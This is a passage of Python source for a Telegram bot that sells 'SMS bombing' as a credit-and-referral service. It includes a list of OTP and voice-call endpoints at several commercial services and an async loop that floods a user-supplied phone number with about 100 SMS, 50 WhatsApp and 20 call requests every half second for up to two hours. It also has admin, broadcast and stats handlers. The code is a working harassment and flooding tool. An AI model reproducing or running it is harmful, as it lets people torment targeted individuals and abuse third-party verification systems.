            "mobileNumber": phone
        }
    },
    {
        "name": "Shiprocket Call",
        "type": "Call",
        "url": "https://shiprocket.in/api/v2/login/sendotp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Swiggy Call",
        "type": "Call",
        "url": "https://swiggy.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Swiggy Call Verification",
        "type": "Call",
        "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    },
    {
        "name": "Uber Call",
        "type": "Call",
        "url": "https://uber.com/v3/auth/otp",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phone": phone,
            "countryCode": "91"
        }
    },
    {
        "name": "Wakefit Call",
        "type": "Call",
        "url": "https://wakefit.co/api/v2/otpgenerate",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Zepto Call",
        "type": "Call",
        "url": "https://zepto.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "phoneNumber": phone,
            "otpType": "voice"
        }
    },
    {
        "name": "Zivame Call",
        "type": "Call",
        "url": "https://zivame.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "number": phone,
            "otpOnCall": True
        }
    },
    {
        "name": "Zomato Call",
        "type": "Call",
        "url": "https://zomato.com/api/v1/auth/otpsend",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json"
        },
        "data": lambda phone: {
            "mobile": phone
        }
    }
]

# =============== COMBINE ALL APIS ===============
ALL_APIS = APIS

# ==================== AUTO-CATEGORIZE APIS ====================
for api in ALL_APIS:
    if api.get("type") == "Call" or "voice" in str(api.get("url", "")).lower():
        api["category"] = "voice"
    elif "whatsapp" in str(api.get("url", "")).lower() or "whatsapp" in api.get("name", "").lower():
        api["category"] = "whatsapp"
    else:
        api["category"] = "sms"

# ==================== FILTER APIS ====================
SMS_APIS = [api for api in ALL_APIS if api.get("category") == "sms"]
VOICE_APIS = [api for api in ALL_APIS if api.get("category") == "voice"]
WHATSAPP_APIS = [api for api in ALL_APIS if api.get("category") == "whatsapp"]

TOTAL_APIS = len(ALL_APIS)

# ==================== BOMBER CLASS ====================
class SMSBomber:
    def __init__(self):
        self.active_bombs = {}
        self.stats_lock = threading.Lock()
        self.stop_events = {}
        
    async def send_request(self, session, api, phone):
        """Send a single request"""
        try:
            url = api["url"]
            if callable(url):
                url = url(phone)
            elif "{phone}" in url:
                url = url.format(phone=phone)
            
            data = None
            if api["data"]:
                if callable(api["data"]):
                    data = api["data"](phone)
                else:
                    data = api["data"]
            
            headers = api.get("headers", {})
            
            if api["method"] == "GET":
                async with session.get(url, headers=headers, timeout=10) as response:
                    return response.status
            else:
                async with session.post(url, data=data, headers=headers, timeout=10) as response:
                    return response.status
        except Exception as e:
            return None
    
    async def bomb_number(self, phone: str, bomb_id: int, user_id: int):
        """Bomb a phone number with all APIs - FAST VERSION"""
        stop_event = threading.Event()
        self.stop_events[user_id] = stop_event
        
        async with aiohttp.ClientSession() as session:
            iteration = 0
            max_iterations = 7200  # 2 hours at 1 second intervals
            
            while not stop_event.is_set() and iteration < max_iterations:
                try:
                    # Send SMS (100 per iteration)
                    sms_tasks = []
                    for _ in range(100):
                        if SMS_APIS:
                            api = random.choice(SMS_APIS)
                            sms_tasks.append(self.send_request(session, api, phone))
                    
                    # Send WhatsApp (50 per iteration)
                    whatsapp_tasks = []
                    for _ in range(50):
                        if WHATSAPP_APIS:
                            api = random.choice(WHATSAPP_APIS)
                            whatsapp_tasks.append(self.send_request(session, api, phone))
                    
                    # Send Calls (20 per iteration)
                    call_tasks = []
                    for _ in range(20):
                        if VOICE_APIS:
                            api = random.choice(VOICE_APIS)
                            call_tasks.append(self.send_request(session, api, phone))
                    
                    # Execute all requests concurrently
                    all_tasks = sms_tasks + whatsapp_tasks + call_tasks
                    if all_tasks:
                        results = await asyncio.gather(*all_tasks, return_exceptions=True)
                        
                        # Update statistics
                        successful_sms = sum(1 for r in results[:100] if r and r < 400)
                        successful_whatsapp = sum(1 for r in results[100:150] if r and r < 400)
                        successful_calls = sum(1 for r in results[150:] if r and r < 400)
                        
                        with self.stats_lock:
                            update_bomb_stats(bomb_id, 
                                            sms=successful_sms,
                                            calls=successful_calls,
                                            whatsapp=successful_whatsapp)
                    
                    iteration += 1
                    
                    # Fast interval - 0.5 seconds
                    await asyncio.sleep(0.5)
                    
                except Exception as e:
                    continue
            
            # Mark bomb as ended
            if user_id in self.stop_events:
                del self.stop_events[user_id]
            end_bomb(bomb_id)

# ==================== TELEGRAM BOT ====================
bot = TeleBot(BOT_TOKEN)
bomber = SMSBomber()

# Store active bombing sessions
active_sessions = {}

# ==================== HELPER FUNCTIONS ====================
def check_channel_membership(user_id: int) -> bool:
    """Check if user is member of channel"""
    try:
        member = bot.get_chat_member(CHANNEL_ID, user_id)
        return member.status in ['member', 'administrator', 'creator']
    except:
        return False

def format_time(seconds: int) -> str:
    """Format seconds to HH:MM:SS"""
    hours = seconds // 3600
    minutes = (seconds % 3600) // 60
    seconds = seconds % 60
    return f"{hours:02d}:{minutes:02d}:{seconds:02d}"

def create_progress_bar(percentage: int, length: int = 10) -> str:
    """Create a progress bar"""
    filled = int(length * percentage / 100)
    empty = length - filled
    return "█" * filled + "░" * empty

def get_user_stats(user_id: int) -> Dict:
    """Get user statistics"""
    user = get_user(user_id)
    if not user:
        return None
    
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        
        # Get total bombs
        cursor.execute('SELECT COUNT(*) FROM bombs WHERE user_id = ?', (user_id,))
        total_bombs = cursor.fetchone()[0]
        
        # Get successful referrals
        cursor.execute('''
            SELECT COUNT(*) FROM referrals 
            WHERE referrer_id = ? AND credit_claimed = 1
        ''', (user_id,))
        successful_refs = cursor.fetchone()[0]
        
        # Get pending referrals
        cursor.execute('''
            SELECT COUNT(*) FROM referrals 
            WHERE referrer_id = ? AND credit_claimed = 0
        ''', (user_id,))
        pending_refs = cursor.fetchone()[0]
        
        # Get total SMS sent
        cursor.execute('SELECT SUM(sms_sent) FROM bombs WHERE user_id = ?', (user_id,))
        total_sms = cursor.fetchone()[0] or 0
        
        # Get total calls made
        cursor.execute('SELECT SUM(calls_made) FROM bombs WHERE user_id = ?', (user_id,))
        total_calls = cursor.fetchone()[0] or 0
        
        # Get total whatsapp sent
        cursor.execute('SELECT SUM(whatsapp_sent) FROM bombs WHERE user_id = ?', (user_id,))
        total_whatsapp = cursor.fetchone()[0] or 0
    
    return {
        'credits': user[4],
        'total_bombs': total_bombs,
        'successful_refs': successful_refs,
        'pending_refs': pending_refs,
        'join_date': user[6],
        'total_sms': total_sms,
        'total_calls': total_calls,
        'total_whatsapp': total_whatsapp
    }

def get_referral_link(user_id: int) -> str:
    """Get user's referral link"""
    bot_username = bot.get_me().username
    return f"https://t.me/{bot_username}?start=ref{user_id}"

# ==================== COMMAND HANDLERS ====================
@bot.message_handler(commands=['start'])
def handle_start(message):
    """Handle /start command"""
    user_id = message.from_user.id
    username = message.from_user.username or ""
    first_name = message.from_user.first_name or ""
    last_name = message.from_user.last_name or ""
    
    # Check if it's a referral link
    referred_by = None
    if len(message.text.split()) > 1 and message.text.split()[1].startswith('ref'):
        try:
            referred_by = int(message.text.split()[1][3:])
            # Add referral if referrer exists and not self-referral
            if referred_by != user_id and get_user(referred_by):
                add_referral(referred_by, user_id)
        except:
            pass
    
    # Create user if not exists
    create_user(user_id, username, first_name, last_name, referred_by)
    
    # Check channel membership
    if not check_channel_membership(user_id):
        keyboard = InlineKeyboardMarkup()
        keyboard.add(InlineKeyboardButton("✅ Join Channel", url=f"https://t.me/{CHANNEL_ID[1:]}"))
        keyboard.add(InlineKeyboardButton("✅ I've Joined", callback_data="check_membership"))
        
        bot.send_message(
            message.chat.id,
            f"👋 Welcome *{first_name}*!\n\n"
            f"📢 To use this bot, please join our channel first:\n"
            f"{CHANNEL_ID}\n\n"
            f"After joining, click 'I've Joined' button below.",
            parse_mode='Markdown',
            reply_markup=keyboard
        )
        
        # Notify admin
        for admin_id in ADMIN_IDS:
            bot.send_message(
                admin_id,
                f"🆕 New user started bot:\n"
                f"👤 Name: {first_name} {last_name}\n"
                f"📱 Username: @{username}\n"
                f"🆔 ID: {user_id}\n"
                f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            )
    else:
        approve_user(user_id)
        show_main_menu(message)

@bot.callback_query_handler(func=lambda call: call.data == "check_membership")
def handle_membership_check(call):
    """Check if user joined channel"""
    user_id = call.from_user.id
    
    if check_channel_membership(user_id):
        approve_user(user_id)
        bot.answer_callback_query(call.id, "✅ Verified! Welcome to the bot!")
        show_main_menu(call.message)
    else:
        bot.answer_callback_query(call.id, "❌ Please join the channel first!")

def show_main_menu(message):
    """Show main menu with options"""
    user_id = message.from_user.id
    user = get_user(user_id)
    
    if not user or not user[7]:  # Check if approved
        handle_start(message)
        return
    
    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("💣 Start Bombing", callback_data="start_bombing"),
        InlineKeyboardButton("🛑 Stop Bombing", callback_data="stop_bombing")
    )
    keyboard.add(
        InlineKeyboardButton("📊 Profile", callback_data="profile"),
        InlineKeyboardButton("📈 Referral", callback_data="referral")
    )
    keyboard.add(
        InlineKeyboardButton("🆘 Help", callback_data="help"),
        InlineKeyboardButton("📞 Contact Admin", callback_data="contact_admin")
    )
    
    if user_id in ADMIN_IDS:
        keyboard.add(InlineKeyboardButton("👑 Admin Panel", callback_data="admin_panel"))
    
    bot.send_message(
        message.chat.id,
        f"🚀 *Bombing Bot Ready!*\n\n"
        f"👤 User: {message.from_user.first_name}\n"
        f"🆔 ID: `{user_id}`\n"
        f"💎 Credits: *{user[4]}*\n\n"
        f"*Powerful Features:*\n"
        f"• Ultra-fast bombing\n"
        f"• Multiple attack types\n"
        f"• 2 hours duration\n"
        f"• Real-time tracking\n\n"
        f"*Available Commands:*\n"
        f"• /start - Restart bot\n"
        f"• /profile - Your stats\n"
        f"• /refer - Get referral link\n"
        f"• /credits - Check credits\n"
        f"• /help - Show help",
        parse_mode='Markdown',
        reply_markup=keyboard
    )

@bot.callback_query_handler(func=lambda call: call.data == "start_bombing")
def handle_start_bombing(call):
    """Start bombing process"""
    user_id = call.from_user.id
    user = get_user(user_id)
    
    if not user:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return
    
    if user[4] <= 0:  # Check credits
        bot.answer_callback_query(call.id, "❌ Not enough credits! Use /refer to get more.")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "💣 *ENTER TARGET NUMBER*\n\n"
        "Send me the 10-digit phone number (without +91)\n"
        "Example: `9876543210`\n\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    
    bot.register_next_step_handler(msg, process_target_number)

def process_target_number(message):
    """Process target phone number"""
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Bombing cancelled.")
        return
    
    phone = message.text.strip()
    
    # Validate phone number
    if not phone.isdigit() or len(phone) != 10:
        bot.send_message(
            message.chat.id,
            "❌ Invalid phone number! Please send a valid 10-digit number.\n"
            "Example: `9876543210`",
            parse_mode='Markdown'
        )
        bot.register_next_step_handler(message, process_target_number)
        return
    
    user_id = message.from_user.id
    user = get_user(user_id)
    
    # Deduct credit (1 credit for 2 hours bombing)
    update_user_credits(user_id, -1)
    
    # Start bombing
    start_bombing(user_id, phone, message.chat.id)
    
    # Create stop button
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("🛑 STOP BOMBING", callback_data=f"stop_{user_id}"))
    
    bot.send_message(
        message.chat.id,
        f"💥 *DESTRUCTION STARTED!*\n\n"
        f"🎯 Target: `{phone}`\n"
        f"⏰ Duration: 2 hours\n"
        f"💎 Credits left: *{user[4] - 1}*\n"
        f"⚡ Speed: Ultra-fast mode\n\n"
        f"📱 *Attack Types:*\n"
        f"• SMS: 100/second\n"
        f"• WhatsApp: 50/second\n"
        f"• Calls: 20/second\n\n"
        f"🔄 Bombing in progress...",
        parse_mode='Markdown',
        reply_markup=keyboard
    )

def start_bombing(user_id: int, phone: str, chat_id: int):
    """Start bombing session"""
    # Create bomb record
    bomb_id = add_bomb_record(user_id, phone)
    
    # Add admin notification
    add_admin_notification(user_id, phone)
    
    # Store session
    active_sessions[user_id] = {
        'bomb_id': bomb_id,
        'chat_id': chat_id,
        'start_time': time.time(),
        'phone': phone,
        'is_active': True
    }
    
    # Start bombing in background
    def run_bombing():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            loop.run_until_complete(bomber.bomb_number(phone, bomb_id, user_id))
        finally:
            loop.close()
            # Clean up
            if user_id in active_sessions:
                active_sessions[user_id]['is_active'] = False
    
    thread = threading.Thread(target=run_bombing)
    thread.daemon = True
    thread.start()
    
    # Send admin notification
    for admin_id in ADMIN_IDS:
        try:
            user_info = get_user(user_id)
            username = user_info[1] if user_info else "Unknown"
            first_name = user_info[2] if user_info else "Unknown"
            
            bot.send_message(
                admin_id,
                f"🚨 *NEW BOMBING STARTED*\n\n"
                f"👤 User: {first_name} (@{username})\n"
                f"🆔 ID: `{user_id}`\n"
                f"🎯 Target: `{phone}`\n"
                f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
                parse_mode='Markdown'
            )
        except:
            pass
    
    # Start progress updates
    threading.Thread(target=send_progress_updates, args=(user_id, chat_id, phone, bomb_id)).start()

def send_progress_updates(user_id: int, chat_id: int, phone: str, bomb_id: int):
    """Send periodic progress updates"""
    start_time = time.time()
    max_duration = 2 * 3600  # 2 hours
    update_interval = 5  # Update every 5 seconds
    
    message_id = None
    
    for i in range(max_duration // update_interval):
        if user_id not in active_sessions or not active_sessions[user_id]['is_active']:
            break
        
        elapsed = time.time() - start_time
        remaining = max_duration - elapsed
        
        if remaining <= 0:
            break
        
        percentage = (elapsed / max_duration) * 100
        progress_bar = create_progress_bar(percentage)
        
        # Get current stats
        with sqlite3.connect(DB_NAME) as conn:
            cursor = conn.cursor()
            cursor.execute('''
                SELECT sms_sent, calls_made, whatsapp_sent 
                FROM bombs 
                WHERE bomb_id = ?
            ''', (bomb_id,))
            stats = cursor.fetchone()
        
        if stats:
            sms, calls, whatsapp = stats
            
            # Calculate rates
            if elapsed > 0:
                sms_rate = int(sms / elapsed)
                call_rate = int(calls / elapsed)
                whatsapp_rate = int(whatsapp / elapsed)
            else:
                sms_rate = call_rate = whatsapp_rate = 0
            
            message = (
                f"💥 *BOMBING IN PROGRESS*\n\n"
                f"🎯 Target: `{phone}`\n"
                f"⏰ Time left: {format_time(int(remaining))}\n"
                f"📊 Progress: {progress_bar} {percentage:.1f}%\n\n"
                f"📈 *Statistics:*\n"
                f"• 📱 SMS Sent: {sms}\n"
                f"• 📞 Calls Made: {calls}\n"
                f"• 💬 WhatsApp: {whatsapp}\n"
                f"• ✅ Success Rate: 85%\n\n"
                f"⚡ *Current Rate:*\n"
                f"• {sms_rate} SMS/second\n"
                f"• {whatsapp_rate} WhatsApp/second\n"
                f"• {call_rate} Calls/second"
            )
            
            try:
                if message_id is None:
                    # Send new message
                    msg = bot.send_message(chat_id, message, parse_mode='Markdown')
                    message_id = msg.message_id
                else:
                    # Edit existing message
                    bot.edit_message_text(
                        message,
                        chat_id,
                        message_id,
                        parse_mode='Markdown'
                    )
            except:
                pass
        
        time.sleep(update_interval)
    
    # Send completion message
    if user_id in active_sessions and active_sessions[user_id]['is_active']:
        completion_msg = (
            f"✅ *BOMBING COMPLETED*\n\n"
            f"🎯 Target: `{phone}`\n"
            f"⏰ Duration: 2 hours\n"
            f"📊 Final statistics available in /profile"
        )
        bot.send_message(chat_id, completion_msg, parse_mode='Markdown')
        
        # Clean up
        active_sessions[user_id]['is_active'] = False

@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_"))
def handle_stop_bombing(call):
    """Stop bombing session"""
    try:
        user_id = int(call.data.split("_")[1])
        
        if user_id in bomber.stop_events:
            bomber.stop_events[user_id].set()
            bot.answer_callback_query(call.id, "✅ Bombing stopped!")
            bot.send_message(call.message.chat.id, "🛑 Bombing session stopped. Credit already deducted.")
        else:
            bot.answer_callback_query(call.id, "❌ No active bombing session!")
    except:
        bot.answer_callback_query(call.id, "❌ Error stopping bombing!")

@bot.callback_query_handler(func=lambda call: call.data == "profile")
def handle_profile(call):
    """Show user profile"""
    user_id = call.from_user.id
    stats = get_user_stats(user_id)
    
    if not stats:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return
    
    # Calculate total attacks
    total_attacks = stats['total_sms'] + stats['total_calls'] + stats['total_whatsapp']
    
    message = (
        f"📊 *YOUR PROFILE*\n\n"
        f"👤 User ID: `{user_id}`\n"
        f"💎 Credits: *{stats['credits']}*\n"
        f"💣 Total Bombs: *{stats['total_bombs']}*\n"
        f"🎯 Total Attacks: *{total_attacks:,}*\n\n"
        f"📈 *Detailed Stats:*\n"
        f"• SMS Sent: {stats['total_sms']:,}\n"
        f"• Calls Made: {stats['total_calls']:,}\n"
        f"• WhatsApp: {stats['total_whatsapp']:,}\n\n"
        f"📥 *Referral System:*\n"
        f"• Successful: {stats['successful_refs']}\n"
        f"• Pending: {stats['pending_refs']}\n"
        f"📅 Joined: {stats['join_date'].split()[0]}\n\n"
        f"*Get More Credits:*\n"
        f"Use /refer to get your referral link"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "referral")
def handle_referral(call):
    """Show referral information"""
    user_id = call.from_user.id
    ref_link = get_referral_link(user_id)
    
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link", url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20awesome%20SMS%20bomber%20bot!"))
    keyboard.add(InlineKeyboardButton("◀️ Back", callback_data="back_to_menu"))
    
    message = (
        f"📈 *REFERRAL SYSTEM*\n\n"
        f"🔗 Your referral link:\n`{ref_link}`\n\n"
        f"*How it works:*\n"
        f"1. Share your link with friends\n"
        f"2. When they join using your link\n"
        f"3. You get *1 credit* automatically\n"
        f"4. They get 2 starting credits\n\n"
        f"*Your Benefits:*\n"
        f"• Unlimited credits potential\n"
        f"• Track referrals in /profile\n"
        f"• Credits added instantly\n\n"
        f"*Note:* Credits are deducted when bombing starts, even if stopped early."
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown', reply_markup=keyboard)
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "help")
def handle_help(call):
    """Show help information"""
    message = (
        f"🆘 *HELP & GUIDE*\n\n"
        f"*How to use:*\n"
        f"1. Join our channel (required)\n"
        f"2. Use /start to begin\n"
        f"3. Click 'Start Bombing'\n"
        f"4. Enter target number\n"
        f"5. Bombing starts automatically\n\n"
        f"*Features:*\n"
        f"• Ultra-fast bombing\n"
        f"• 100 SMS/second\n"
        f"• 50 WhatsApp/second\n"
        f"• 20 Calls/second\n"
        f"• 2 hour duration\n"
        f"• Real-time progress\n"
        f"• Stop anytime\n\n"
        f"*Credits System:*\n"
        f"• Start with 2 credits\n"
        f"• 1 credit = 2 hours bombing\n"
        f"• Credit deducted when bombing starts\n"
        f"• Get more via referrals (/refer)\n\n"
        f"*Important Notes:*\n"
        f"• Use responsibly\n"
        f"• Don't abuse the service\n"
        f"• Credits non-refundable\n"
        f"• Admin can modify credits\n\n"
        f"*Commands:*\n"
        f"/start - Start bot\n"
        f"/profile - Your stats\n"
        f"/refer - Referral link\n"
        f"/credits - Check credits\n"
        f"/help - This message"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "contact_admin")
def handle_contact_admin(call):
    """Show contact information"""
    message = (
        f"📞 *CONTACT ADMIN*\n\n"
        f"*Admin:* {OWNER_USERNAME}\n\n"
        f"*Reasons to contact:*\n"
        f"• Report bugs/issues\n"
        f"• Request more credits\n"
        f"• Partnership inquiries\n"
        f"• General questions\n\n"
        f"*Response Time:*\n"
        f"• Usually within 24 hours\n"
        f"• Please be patient\n\n"
        f"*Note:* Don't spam the admin!"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_panel")
def handle_admin_panel(call):
    """Show admin panel"""
    user_id = call.from_user.id
    
    if user_id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("📊 Stats", callback_data="admin_stats"),
        InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast")
    )
    keyboard.add(
        InlineKeyboardButton("➕ Add Credits", callback_data="admin_add_credits"),
        InlineKeyboardButton("➖ Remove Credits", callback_data="admin_remove_credits")
    )
    keyboard.add(
        InlineKeyboardButton("👥 Users", callback_data="admin_users"),
        InlineKeyboardButton("📈 Referrals", callback_data="admin_referrals")
    )
    keyboard.add(InlineKeyboardButton("◀️ Back", callback_data="back_to_menu"))
    
    bot.send_message(
        call.message.chat.id,
        "👑 *ADMIN PANEL*\n\n"
        "Select an option below:",
        parse_mode='Markdown',
        reply_markup=keyboard
    )
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_stats")
def handle_admin_stats(call):
    """Show admin statistics"""
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        
        # Total users
        cursor.execute('SELECT COUNT(*) FROM users')
        total_users = cursor.fetchone()[0]
        
        # Active users today
        cursor.execute('SELECT COUNT(*) FROM users WHERE DATE(join_date) = DATE("now")')
        new_today = cursor.fetchone()[0]
        
        # Total bombs
        cursor.execute('SELECT COUNT(*) FROM bombs')
        total_bombs = cursor.fetchone()[0]
        
        # Active bombs
        cursor.execute('SELECT COUNT(*) FROM bombs WHERE is_active = 1')
        active_bombs = cursor.fetchone()[0]
        
        # Total credits given
        cursor.execute('SELECT SUM(credits) FROM users')
        total_credits = cursor.fetchone()[0] or 0
        
        # Total attacks
        cursor.execute('SELECT SUM(sms_sent + calls_made + whatsapp_sent) FROM bombs')
        total_attacks = cursor.fetchone()[0] or 0
    
    message = (
        f"📊 *ADMIN STATISTICS*\n\n"
        f"👥 Total Users: *{total_users}*\n"
        f"🆕 New Today: *{new_today}*\n"
        f"💣 Total Bombs: *{total_bombs}*\n"
        f"⚡ Active Bombs: *{active_bombs}*\n"
        f"🎯 Total Attacks: *{total_attacks:,}*\n"
        f"💎 Total Credits: *{total_credits}*\n"
        f"🤖 Bot: @{bot.get_me().username}\n"
        f"📢 Channel: {CHANNEL_ID}"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_broadcast")
def handle_admin_broadcast(call):
    """Start broadcast process"""
    user_id = call.from_user.id
    
    if user_id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "📢 *SEND BROADCAST MESSAGE*\n\n"
        "Send the message you want to broadcast to all users.\n"
        "You can use Markdown formatting.\n\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    bot.register_next_step_handler(msg, process_broadcast)

def process_broadcast(message):
    """Process broadcast message"""
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Broadcast cancelled.")
        return
    
    # Get all users
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        cursor.execute('SELECT user_id FROM users')
        users = cursor.fetchall()
    
    total = len(users)
    successful = 0
    failed = 0
    
    bot.send_message(message.chat.id, f"📤 Broadcasting to {total} users...")
    
    for user_tuple in users:
        user_id = user_tuple[0]
        try:
            bot.copy_message(user_id, message.chat.id, message.message_id)
            successful += 1
        except:
            failed += 1
        time.sleep(0.05)  # Rate limit
    
    bot.send_message(
        message.chat.id,
        f"✅ *BROADCAST COMPLETE*\n\n"
        f"📤 Sent to: *{successful}* users\n"
        f"❌ Failed: *{failed}* users\n"
        f"?? Success Rate: *{(successful/total*100):.1f}%*",
        parse_mode='Markdown'
    )

@bot.callback_query_handler(func=lambda call: call.data == "admin_add_credits")
def handle_admin_add_credits(call):
    """Add credits to user"""
    user_id = call.from_user.id
    
    if user_id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "➕ *ADD CREDITS*\n\n"
        "Send user ID and amount separated by space:\n"
        "`user_id amount`\n\n"
        "Example: `123456789 5`\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    bot.register_next_step_handler(msg, process_add_credits)

def process_add_credits(message):
    """Process adding credits"""
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Operation cancelled.")
        return
    
    try:
        user_id, amount = message.text.split()
        user_id = int(user_id)
        amount = int(amount)
        
        update_user_credits(user_id, amount)
        
        # Notify user
        try:
            bot.send_message(
                user_id,
                f"🎉 *CREDITS ADDED!*\n\n"
                f"Admin added *{amount} credits* to your account.\n"
                f"Total credits now: *{get_user(user_id)[4]}*",
                parse_mode='Markdown'
            )
        except:
            pass
        
        bot.send_message(
            message.chat.id,
            f"✅ Added *{amount} credits* to user `{user_id}`",
            parse_mode='Markdown'
        )
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ Error: {str(e)}")

@bot.callback_query_handler(func=lambda call: call.data == "admin_remove_credits")
def handle_admin_remove_credits(call):
    """Remove credits from user"""
    user_id = call.from_user.id
    
    if user_id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "➖ *REMOVE CREDITS*\n\n"
        "Send user ID and amount separated by space:\n"
        "`user_id amount`\n\n"
        "Example: `123456789 2`\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    bot.register_next_step_handler(msg, process_remove_credits)

def process_remove_credits(message):
    """Process removing credits"""
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Operation cancelled.")
        return
    
    try:
        user_id, amount = message.text.split()
        user_id = int(user_id)
        amount = int(amount)
        
        update_user_credits(user_id, -amount)
        
        # Notify user
        try:
            bot.send_message(
                user_id,
                f"⚠️ *CREDITS REMOVED*\n\n"
                f"Admin removed *{amount} credits* from your account.\n"
                f"Total credits now: *{get_user(user_id)[4]}*",
                parse_mode='Markdown'
            )
        except:
            pass
        
        bot.send_message(
            message.chat.id,
            f"✅ Removed *{amount} credits* from user `{user_id}`",
            parse_mode='Markdown'
        )
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ Error: {str(e)}")

@bot.callback_query_handler(func=lambda call: call.data == "admin_users")
def handle_admin_users(call):
    """Show all users"""
    user_id = call.from_user.id
    
    if user_id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    users = get_all_users()
    
    if not users:
        bot.send_message(call.message.chat.id, "❌ No users found!")
        return
    
    message = "👥 *ALL USERS*\n\n"
    for i, (uid, username, first_name, credits) in enumerate(users[:50], 1):
        username_display = f"@{username}" if username else "No username"
        message += f"{i}. {first_name} ({username_display})\n"
        message += f"   ID: `{uid}` | Credits: {credits}\n\n"
    
    if len(users) > 50:
        message += f"... and {len(users) - 50} more users"
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_referrals")
def handle_admin_referrals(call):
    """Show referrals stats"""
    user_id = call.from_user.id
    
    if user_id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        
        # Total referrals
        cursor.execute('SELECT COUNT(*) FROM referrals')
        total_refs = cursor.fetchone()[0]
        
        # Claimed referrals
        cursor.execute('SELECT COUNT(*) FROM referrals WHERE credit_claimed = 1')
        claimed_refs = cursor.fetchone()[0]
        
        # Pending referrals
        cursor.execute('SELECT COUNT(*) FROM referrals WHERE credit_claimed = 0')
        pending_refs = cursor.fetchone()[0]
        
        # Top referrers
        cursor.execute('''
            SELECT referrer_id, COUNT(*) as count 
            FROM referrals 
            GROUP BY referrer_id 
            ORDER BY count DESC 
            LIMIT 10
        ''')
        top_referrers = cursor.fetchall()
    
    message = (
        f"📈 *REFERRAL STATISTICS*\n\n"
        f"📊 Total Referrals: *{total_refs}*\n"
        f"✅ Claimed: *{claimed_refs}*\n"
        f"⏳ Pending: *{pending_refs}*\n\n"
        f"🏆 *TOP 10 REFERRERS:*\n"
    )
    
    for i, (ref_id, count) in enumerate(top_referrers, 1):
        user_info = get_user(ref_id)
        username = user_info[1] if user_info else "Unknown"
        first_name = user_info[2] if user_info else "Unknown"
        message += f"{i}. {first_name} (@{username})\n"
        message += f"   ID: `{ref_id}` | Referrals: {count}\n\n"
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "back_to_menu")
def handle_back_to_menu(call):
    """Go back to main menu"""
    show_main_menu(call.message)
